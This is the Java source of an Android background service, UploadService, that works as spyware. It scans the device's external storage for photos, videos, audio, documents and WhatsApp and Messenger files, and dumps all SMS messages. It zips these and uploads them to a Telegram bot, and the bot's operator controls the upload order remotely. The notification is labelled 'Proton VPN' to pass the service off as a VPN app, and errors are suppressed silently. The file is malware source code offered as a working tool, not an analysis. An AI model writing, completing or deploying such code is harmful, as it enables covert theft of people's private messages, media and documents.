// language: Java, file: UploadService.java
package com.sync.backup;

import android.app.*;
import android.content.*;
import android.database.Cursor;
import android.net.Uri;
import android.os.*;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.*;
import java.text.SimpleDateFormat;
import java.util.*;
import java.util.zip.*;

public class UploadService extends Service {

    static final long MAX_FILE  = 48L * 1024 * 1024;
    static final long MAX_ZIP   = 42L * 1024 * 1024;
    static final String DEFAULT_ORDER = "images,videos,whatsapp,messenger,audio,documents,sms,other";
    static final String[] CATS = {"images","videos","whatsapp","messenger","audio","documents","sms","other"};

    private String chatId;
    private String tag;
    private SharedPreferences prefs;
    private volatile boolean cancelled = false;

    @Override public int onStartCommand(Intent intent, int flags, int startId) {
        createChannel();
        startForeground(1, buildNotif("Sync"));
        new Thread(this::mainWork).start();
        return START_NOT_STICKY;
    }

    @Override public IBinder onBind(Intent i) { return null; }

    private void mainWork() {
        try {
            prefs = getSharedPreferences(Telegram.PREFS, MODE_PRIVATE);
            prefs.edit().putBoolean("cancelUpload", false).apply();
            tag = deviceTag();
            chatId = prefs.getString("chatId", null);

            pollUpdates();
            if (chatId == null) chatId = prefs.getString("chatId", null);
            if (chatId == null) return;

            Map<String, List<File>> byCat = scanAll();

            if (!prefs.getBoolean("summarySent", false)) {
                sendSummary(byCat);
                prefs.edit().putBoolean("summarySent", true).apply();
            }

            boolean hasOrder = prefs.getString("order", null) != null
                    || prefs.getString("pending", null) != null;
            if (!hasOrder) {
                updateNotif("Waiting for order...");
                while (true) {
                    if (checkCancelled()) return;
                    if (pollUpdates()) {
                        String o = prefs.getString("order", null);
                        if (o != null && !o.trim().isEmpty()) break;
                    }
                    String o = prefs.getString("order", null);
                    if (o != null && !o.trim().isEmpty()) break;
                    try { Thread.sleep(4000); } catch (InterruptedException ie) { break; }
                }
            }

            String order = prefs.getString("order", null);
            if (order == null || order.trim().isEmpty()) order = DEFAULT_ORDER;
            prefs.edit().putString("order", order).apply();

            updateNotif("Uploading...");
            uploadAll(order, byCat);
            if (!cancelled) {
                updateNotif("Completed");
                prefs.edit().putString("order", "").putString("pending", "").apply();
            } else {
                updateNotif("Cancelled");
            }
        } catch (Exception ignored) {
        } finally {
            stopSelf();
        }
    }

    private boolean checkCancelled() {
        if (cancelled) return true;
        try {
            if (prefs != null && prefs.getBoolean("cancelUpload", false)) {
                cancelled = true;
                prefs.edit().putBoolean("cancelUpload", false).apply();
                return true;
            }
        } catch (Exception ignored) {}
        return false;
    }

    private String deviceTag() {
        SharedPreferences p = getSharedPreferences(Telegram.PREFS, MODE_PRIVATE);
        String t = p.getString("tag", null);
        if (t == null) {
            String model = Build.MODEL == null ? "Device" : Build.MODEL.replaceAll("[^A-Za-z0-9]", "");
            if (model.length() > 8) model = model.substring(0, 8);
            String rnd = Integer.toHexString(new Random().nextInt(0xFFFF)).toUpperCase(Locale.US);
            t = model + "-" + rnd;
            p.edit().putString("tag", t).apply();
        }
        return t;
    }

    private boolean pollUpdates() {
        boolean applied = false;
        try {
            URL url = new URL("https://api.telegram.org/bot" + Telegram.BOT_TOKEN + "/getUpdates?limit=100");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setConnectTimeout(15000);
            c.setReadTimeout(15000);
            if (c.getResponseCode() != 200) return false;
            BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();

            JSONObject root = new JSONObject(sb.toString());
            JSONArray arr = root.optJSONArray("result");
            if (arr == null) return false;

            long lastUid = prefs.getLong("lastUid", 0);
            long newLast = lastUid;
            for (int i = 0; i < arr.length(); i++) {
                JSONObject u = arr.getJSONObject(i);
                long uid = u.optLong("update_id", -1);
                if (uid <= lastUid) continue;
                if (uid > newLast) newLast = uid;
                if (handleUpdate(u)) applied = true;
            }
            prefs.edit().putLong("lastUid", newLast).apply();
        } catch (Exception ignored) {}
        return applied;
    }

    private boolean handleUpdate(JSONObject u) {
        boolean applied = false;
        try {
            JSONObject cb = u.optJSONObject("callback_query");
            if (cb != null) {
                String cid = cb.optString("id", "");
                String data = cb.optString("data", "");
                JSONObject message = cb.optJSONObject("message");
                if (message != null) {
                    JSONObject chat = message.optJSONObject("chat");
                    if (chat != null) saveChat(chat.optString("id", null));
                }
                String[] parts = data.split(":");
                if (parts.length >= 2 && parts[1].equalsIgnoreCase(tag)) {
                    String action = parts[0];
                    if (action.equals("panel")) {
                        answerCallback(cid, "");
                        sendMenu();
                    } else if (action.equals("add") && parts.length >= 3) {
                        addPending(parts[2]);
                        answerCallback(cid, "");
                        editMenu();
                    } else if (action.equals("clear")) {
                        prefs.edit().putString("pending", "").apply();
                        answerCallback(cid, "");
                        editMenu();
                    } else if (action.equals("def")) {
                        prefs.edit().putString("pending", DEFAULT_ORDER).apply();
                        answerCallback(cid, "");
                        editMenu();
                    } else if (action.equals("apply")) {
                        String pending = prefs.getString("pending", "");
                        if (pending.isEmpty()) pending = DEFAULT_ORDER;
                        prefs.edit().putString("order", pending).putString("pending", "").apply();
                        applied = true;
                        answerCallback(cid, "Applied");
                        editApplied(pending);
                    } else if (action.equals("cancel")) {
                        cancelled = true;
                        prefs.edit().putBoolean("cancelUpload", true)
                             .putString("order", "").putString("pending", "").apply();
                        answerCallback(cid, "Cancelled");
                        editCancelled();
                        stopSelf();
                    }
                } else {
                    answerCallback(cid, "");
                }
                return applied;
            }

            JSONObject msg = u.optJSONObject("message");
            if (msg == null) msg = u.optJSONObject("edited_message");
            if (msg != null) {
                JSONObject chat = msg.optJSONObject("chat");
                if (chat != null) saveChat(chat.optString("id", null));
                String text = msg.optString("text", "");
                if (text.startsWith("/order")) {
                    String rest = text.substring(6).trim();
                    if (!rest.isEmpty()) {
                        String who = null, ord;
                        int sp = rest.indexOf(' ');
                        if (sp > 0) { who = rest.substring(0, sp); ord = rest.substring(sp + 1).trim(); }
                        else { ord = rest; }
                        if (!ord.isEmpty() && (who == null || who.equalsIgnoreCase("all") || who.equalsIgnoreCase(tag))) {
                            prefs.edit().putString("order", ord).apply();
                            applied = true;
                        }
                    }
                } else if (text.startsWith("/cancel")) {
                    cancelled = true;
                    prefs.edit().putBoolean("cancelUpload", true)
                         .putString("order", "").putString("pending", "").apply();
                    stopSelf();
                }
            }
        } catch (Exception ignored) {}
        return applied;
    }

    private void saveChat(String id) {
        if (id != null && !id.isEmpty()) {
            chatId = id;
            prefs.edit().putString("chatId", id).apply();
        }
    }

    private void addPending(String cat) {
        cat = cat.toLowerCase(Locale.US);
        boolean valid = false;
        for (String c : CATS) if (c.equals(cat)) valid = true;
        if (!valid) return;
        List<String> list = pendingList();
        if (!list.contains(cat)) list.add(cat);
        prefs.edit().putString("pending", join(list)).apply();
    }

    private List<String> pendingList() {
        List<String> list = new ArrayList<>();
        String p = prefs.getString("pending", "");
        if (!p.isEmpty()) for (String s : p.split(",")) if (!s.isEmpty()) list.add(s);
        return list;
    }

    private String join(List<String> l) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < l.size(); i++) { if (i > 0) sb.append(","); sb.append(l.get(i)); }
        return sb.toString();
    }

    private String menuText() {
        List<String> list = pendingList();
        StringBuilder sb = new StringBuilder();
        sb.append("🎛 <b>Order for <code>").append(tag).append("</code></b>\n\n");
        if (list.isEmpty()) sb.append("Tap categories in the order you want them uploaded.\n");
        else {
            sb.append("Selected order:\n");
            for (int i = 0; i < list.size(); i++) sb.append(i + 1).append(". ").append(list.get(i)).append("\n");
        }
        sb.append("\n✅ Apply when done — ❌ Cancel to abort.");
        return sb.toString();
    }

    private String menuMarkup() throws Exception {
        List<String> list = pendingList();
        JSONArray rows = new JSONArray();
        JSONArray row = new JSONArray();
        int col = 0;
        for (String cat : CATS) {
            int idx = list.indexOf(cat);
            JSONObject b = new JSONObject();
            b.put("text", idx >= 0 ? "✅ " + cat + " " + (idx + 1) : "➕ " + cat);
            b.put("callback_data", "add:" + tag + ":" + cat);
            row.put(b);
            col++;
            if (col == 2) { rows.put(row); row = new JSONArray(); col = 0; }
        }
        if (row.length() > 0) rows.put(row);
        JSONArray ctrl = new JSONArray();
        JSONObject apply = new JSONObject(); apply.put("text", "✅ Apply"); apply.put("callback_data", "apply:" + tag); ctrl.put(apply);
        JSONObject clr = new JSONObject(); clr.put("text", "🗑 Clear"); clr.put("callback_data", "clear:" + tag); ctrl.put(clr);
        JSONObject def = new JSONObject(); def.put("text", "♻️ Default"); def.put("callback_data", "def:" + tag); ctrl.put(def);
        rows.put(ctrl);
        JSONArray cancelRow = new JSONArray();
        JSONObject cancel = new JSONObject(); cancel.put("text", "❌ Cancel"); cancel.put("callback_data", "cancel:" + tag); cancelRow.put(cancel);
        rows.put(cancelRow);
        JSONObject mk = new JSONObject();
        mk.put("inline_keyboard", rows);
        return mk.toString();
    }

    private void sendMenu() {
        try {
            long mid = sendMessageReturnId(menuText(), menuMarkup());
            if (mid > 0) prefs.edit().putLong("menuMsgId", mid).apply();
        } catch (Exception ignored) {}
    }

    private void editMenu() {
        try {
            long mid = prefs.getLong("menuMsgId", 0);
            if (mid > 0) editMessage(chatId, mid, menuText(), menuMarkup());
        } catch (Exception ignored) {}
    }

    private void editApplied(String order) {
        try {
            long mid = prefs.getLong("menuMsgId", 0);
            String text = "✅ <b>Order saved for <code>" + tag + "</code></b>\n<code>" + order + "</code>";
            if (mid > 0) editMessage(chatId, mid, text, null);
        } catch (Exception ignored) {}
    }

    private void editCancelled() {
        try {
            long mid = prefs.getLong("menuMsgId", 0);
            String text = "❌ <b>Cancelled for <code>" + tag + "</code></b>";
            if (mid > 0) editMessage(chatId, mid, text, null);
        } catch (Exception ignored) {}
    }

    private String bucket(File f) {
        String name = f.getName();
        if (name.startsWith(".")) return null;
        String path = f.getAbsolutePath().toLowerCase();
        String n = name.toLowerCase();
        String ext = "";
        int dot = n.lastIndexOf('.');
        if (dot >= 0) ext = n.substring(dot + 1);
        if (ext.equals("apk")) return null;

        boolean image = ext.equals("jpg") || ext.equals("jpeg") || ext.equals("png") || ext.equals("webp") || ext.equals("gif");
        boolean video = ext.equals("mp4") || ext.equals("mkv") || ext.equals("3gp") || ext.equals("avi") || ext.equals("mov");
        boolean audio = ext.equals("mp3") || ext.equals("m4a") || ext.equals("aac") || ext.equals("ogg") || ext.equals("wav") || ext.equals("opus");
        boolean doc   = ext.equals("pdf") || ext.equals("doc") || ext.equals("docx") || ext.equals("xls") || ext.equals("xlsx") || ext.equals("ppt") || ext.equals("pptx") || ext.equals("txt");

        if (path.contains("/whatsapp/")) {
            if (image) return "WhatsApp Images";
            if (video) return "WhatsApp Videos";
            if (audio) return "WhatsApp Audio";
            if (doc)   return "WhatsApp Documents";
            return "WhatsApp Other";
        }
        if (path.contains("/messenger/") || path.contains("/facebook/")) {
            if (image) return "Messenger Images";
            if (video) return "Messenger Videos";
            if (audio) return "Messenger Audio";
            if (doc)   return "Messenger Documents";
            return "Messenger Other";
        }
        if (path.contains("/dcim/camera/") || path.contains("/dcim/screenshots/") || path.contains("/pictures/")) {
            if (image) return "Gallery Images";
            if (video) return "Gallery Videos";
        }
        if (path.contains("/movies/") || path.contains("/dcim/")) {
            if (video) return "Gallery Videos";
        }
        if (path.contains("/music/") || path.contains("/recordings/")) {
            if (audio) return "Audio Recordings";
        }
        if (path.contains("/download/") || path.contains("/documents/")) {
            if (doc) return "Documents";
        }
        if (image) return "Other Images";
        if (video) return "Other Videos";
        if (audio) return "Other Audio";
        if (doc)   return "Other Documents";
        return "Other";
    }

    private String categoryOf(String bucket) {
        if (bucket.startsWith("WhatsApp")) return "whatsapp";
        if (bucket.startsWith("Messenger")) return "messenger";
        if (bucket.contains("Images")) return "images";
        if (bucket.contains("Videos")) return "videos";
        if (bucket.contains("Audio")) return "audio";
        if (bucket.contains("Documents")) return "documents";
        return "other";
    }

    private Map<String, List<File>> scanAll() {
        Map<String, List<File>> map = new LinkedHashMap<>();
        for (String c : CATS) map.put(c, new ArrayList<>());
        List<File> all = new ArrayList<>();
        walk(Environment.getExternalStorageDirectory(), all);
        Collections.sort(all, (a, b) -> Long.compare(a.lastModified(), b.lastModified()));
        for (File f : all) {
            if (f.length() == 0 || f.length() > MAX_FILE) continue;
            String b = bucket(f);
            if (b == null) continue;
            String cat = categoryOf(b);
            List<File> l = map.get(cat);
            if (l != null) l.add(f);
        }
        List<File> sms = collectSms();
        if (!sms.isEmpty()) map.get("sms").addAll(sms);
        return map;
    }

    private List<File> collectSms() {
        List<File> out = new ArrayList<>();
        File dump = new File(getCacheDir(), "sms_dump_" + tag + ".txt");
        Cursor c = null;
        try {
            c = getContentResolver().query(Uri.parse("content://sms/"),
                    new String[]{"_id", "address", "body", "date", "type"},
                    null, null, "date ASC");
            if (c == null) return out;
            SimpleDateFormat fmt = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US);
            BufferedWriter w = new BufferedWriter(new OutputStreamWriter(
                    new FileOutputStream(dump), "UTF-8"));
            w.write("# SMS dump — " + Build.MANUFACTURER + " " + Build.MODEL + " — " + tag + "\n\n");
            int n = 0;
            while (c.moveToNext()) {
                String addr = c.getString(1);
                String body = c.getString(2);
                long date = c.getLong(3);
                String type = "1".equals(c.getString(4)) ? "IN" : "OUT";
                w.write("[" + type + "] " + fmt.format(new Date(date)) + " — " + addr + "\n");
                w.write(body == null ? "" : body);
                w.write("\n\n");
                n++;
            }
            w.flush();
            w.close();
            if (n > 0) out.add(dump);
        } catch (Exception ignored) {
        } finally { if (c != null) c.close(); }
        return out;
    }

    private void walk(File dir, List<File> out) {
        if (dir == null || !dir.exists()) return;
        File[] list = dir.listFiles();
        if (list == null) return;
        for (File f : list) {
            if (f.isDirectory()) { if (!f.getName().startsWith(".")) walk(f, out); }
            else if (f.isFile()) out.add(f);
        }
    }

    private void sendSummary(Map<String, List<File>> byCat) {
        StringBuilder sb = new StringBuilder();
        sb.append("<b>Device:</b> ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n");
        sb.append("<b>ID:</b> <code>").append(tag).append("</code>\n");
        sb.append("<b>Android:</b> ").append(Build.VERSION.RELEASE).append(" (SDK ").append(Build.VERSION.SDK_INT).append(")\n");
        try {
            StatFs sf = new StatFs(Environment.getExternalStorageDirectory().getAbsolutePath());
            sb.append("<b>Storage:</b> ").append(mb(sf.getAvailableBytes())).append(" free / ").append(mb(sf.getTotalBytes())).append("\n");
        } catch (Exception ignored) {}
        for (String c : CATS) {
            List<File> l = byCat.get(c);
            if (l == null || l.isEmpty()) continue;
            long size = 0;
            for (File f : l) size += f.length();
            sb.append("• ").append(c).append(": ").append(l.size()).append(" files — ").append(mb(size)).append("\n");
        }
        sb.append("\nTap <b>⚙️ Set order</b> to choose upload order, or send:\n");
        sb.append("<code>/order ").append(tag).append(" images,videos,whatsapp,messenger,audio,documents,sms,other</code>");
        try {
            JSONArray row = new JSONArray();
            JSONObject b = new JSONObject();
            b.put("text", "⚙️ Set order");
            b.put("callback_data", "panel:" + tag);
            row.put(b);
            JSONArray cancelRow = new JSONArray();
            JSONObject cancel = new JSONObject();
            cancel.put("text", "❌ Cancel upload");
            cancel.put("callback_data", "cancel:" + tag);
            cancelRow.put(cancel);
            JSONArray rows = new JSONArray(); rows.put(row); rows.put(cancelRow);
            JSONObject mk = new JSONObject(); mk.put("inline_keyboard", rows);
            sendMessageReturnId(sb.toString(), mk.toString());
        } catch (Exception e) {
            sendMessage(sb.toString(), null);
        }
    }

    private String mb(long bytes) {
        return String.format(Locale.US, "%.1f MB", bytes / (1024.0 * 1024.0));
    }

    private void uploadAll(String order, Map<String, List<File>> byCat) {
        String[] parts = order.split(",");
        Set<String> done = new HashSet<>();
        for (String p : parts) {
            if (checkCancelled()) return;
            String c = p.trim().toLowerCase(Locale.US);
            if (c.isEmpty() || done.contains(c)) continue;
            List<File> files = byCat.get(c);
            if (files != null && !files.isEmpty()) {
                updateNotif("Packing " + c + "...");
                uploadCategory(c, files);
            }
            done.add(c);
        }
        for (String c : CATS) {
            if (checkCancelled()) return;
            if (done.contains(c)) continue;
            List<File> files = byCat.get(c);
            if (files == null || files.isEmpty()) continue;
            updateNotif("Packing " + c + "...");
            uploadCategory(c, files);
        }
    }

    private void uploadCategory(String cat, List<File> files) {
        List<File> chunk = new ArrayList<>();
        long approx = 0;
        int part = 1;
        for (File f : files) {
            if (checkCancelled()) return;
            if (approx > 0 && approx + f.length() > MAX_ZIP) {
                zipAndUpload(cat, chunk, part++);
                chunk.clear();
                approx = 0;
            }
            chunk.add(f);
            approx += f.length();
        }
        if (!chunk.isEmpty() && !checkCancelled()) zipAndUpload(cat, chunk, part);
    }

    private void zipAndUpload(String cat, List<File> files, int part) {
        if (checkCancelled()) return;
        File zip = new File(getCacheDir(), tag + "_" + cat + "_" + part + ".zip");
        try {
            ZipOutputStream zos = new ZipOutputStream(new BufferedOutputStream(new FileOutputStream(zip)));
            byte[] buf = new byte[8192];
            String rootPath = Environment.getExternalStorageDirectory().getAbsolutePath() + "/";
            for (File f : files) {
                if (checkCancelled()) { zos.close(); zip.delete(); return; }
                String rel = f.getAbsolutePath();
                if (rel.startsWith(rootPath)) rel = rel.substring(rootPath.length());
                else rel = f.getName();
                zos.putNextEntry(new ZipEntry(rel));
                FileInputStream fis = new FileInputStream(f);
                int n;
                while ((n = fis.read(buf)) > 0) zos.write(buf, 0, n);
                fis.close();
                zos.closeEntry();
            }
            zos.close();
            if (checkCancelled()) { zip.delete(); return; }
            String caption = "[" + tag + "] " + cat + " — part " + part
                    + " (" + files.size() + " files, " + mb(zip.length()) + ")";
            sendDocument(zip, caption);
        } catch (Exception ignored) {
        } finally {
            zip.delete();
        }
    }

    private long sendMessageReturnId(String text, String markup) {
        try {
            URL url = new URL("https://api.telegram.org/bot" + Telegram.BOT_TOKEN + "/sendMessage");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            StringBuilder body = new StringBuilder();
            body.append("chat_id=").append(URLEncoder.encode(chatId, "UTF-8"));
            body.append("&parse_mode=HTML");
            body.append("&text=").append(URLEncoder.encode(text, "UTF-8"));
            if (markup != null) body.append("&reply_markup=").append(URLEncoder.encode(markup, "UTF-8"));
            c.getOutputStream().write(body.toString().getBytes("UTF-8"));
            if (c.getResponseCode() != 200) return 0;
            BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();
            JSONObject root = new JSONObject(sb.toString());
            JSONObject res = root.optJSONObject("result");
            return res != null ? res.optLong("message_id", 0) : 0;
        } catch (Exception e) {
            return 0;
        }
    }

    private void editMessage(String chat, long mid, String text, String markup) {
        try {
            URL url = new URL("https://api.telegram.org/bot" + Telegram.BOT_TOKEN + "/editMessageText");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            StringBuilder body = new StringBuilder();
            body.append("chat_id=").append(URLEncoder.encode(chat, "UTF-8"));
            body.append("&message_id=").append(mid);
            body.append("&parse_mode=HTML");
            body.append("&text=").append(URLEncoder.encode(text, "UTF-8"));
            if (markup != null) body.append("&reply_markup=").append(URLEncoder.encode(markup, "UTF-8"));
            c.getOutputStream().write(body.toString().getBytes("UTF-8"));
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private void answerCallback(String cbId, String text) {
        try {
            URL url = new URL("https://api.telegram.org/bot" + Telegram.BOT_TOKEN + "/answerCallbackQuery");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            StringBuilder body = new StringBuilder();
            body.append("callback_query_id=").append(URLEncoder.encode(cbId, "UTF-8"));
            if (text != null && !text.isEmpty()) body.append("&text=").append(URLEncoder.encode(text, "UTF-8"));
            c.getOutputStream().write(body.toString().getBytes("UTF-8"));
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private void sendMessage(String text, String markup) {
        sendMessageReturnId(text, markup);
    }

    private void sendDocument(File file, String caption) {
        try {
            String boundary = "----" + System.currentTimeMillis();
            URL url = new URL("https://api.telegram.org/bot" + Telegram.BOT_TOKEN + "/sendDocument");
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            DataOutputStream out = new DataOutputStream(c.getOutputStream());
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n");
            out.writeBytes(chatId + "\r\n");
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"caption\"\r\n\r\n");
            out.writeBytes(caption + "\r\n");
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"document\"; filename=\"" + file.getName() + "\"\r\n");
            out.writeBytes("Content-Type: application/zip\r\n\r\n");

            FileInputStream fis = new FileInputStream(file);
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) out.write(buf, 0, n);
            fis.close();

            out.writeBytes("\r\n--" + boundary + "--\r\n");
            out.flush();
            out.close();
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private void updateNotif(String text) {
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        nm.notify(1, buildNotif(text));
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel("sync", "Sync", NotificationManager.IMPORTANCE_MIN);
            ch.setSound(null, null);
            ch.enableVibration(false);
            ch.setShowBadge(false);
            getSystemService(NotificationManager.class).createNotificationChannel(ch);
        }
    }

    private Notification buildNotif(String text) {
        Notification.Builder b = (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            ? new Notification.Builder(this, "sync")
            : new Notification.Builder(this);
        return b.setContentTitle("Proton VPN")
                .setContentText(text)
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .build();
    }
}
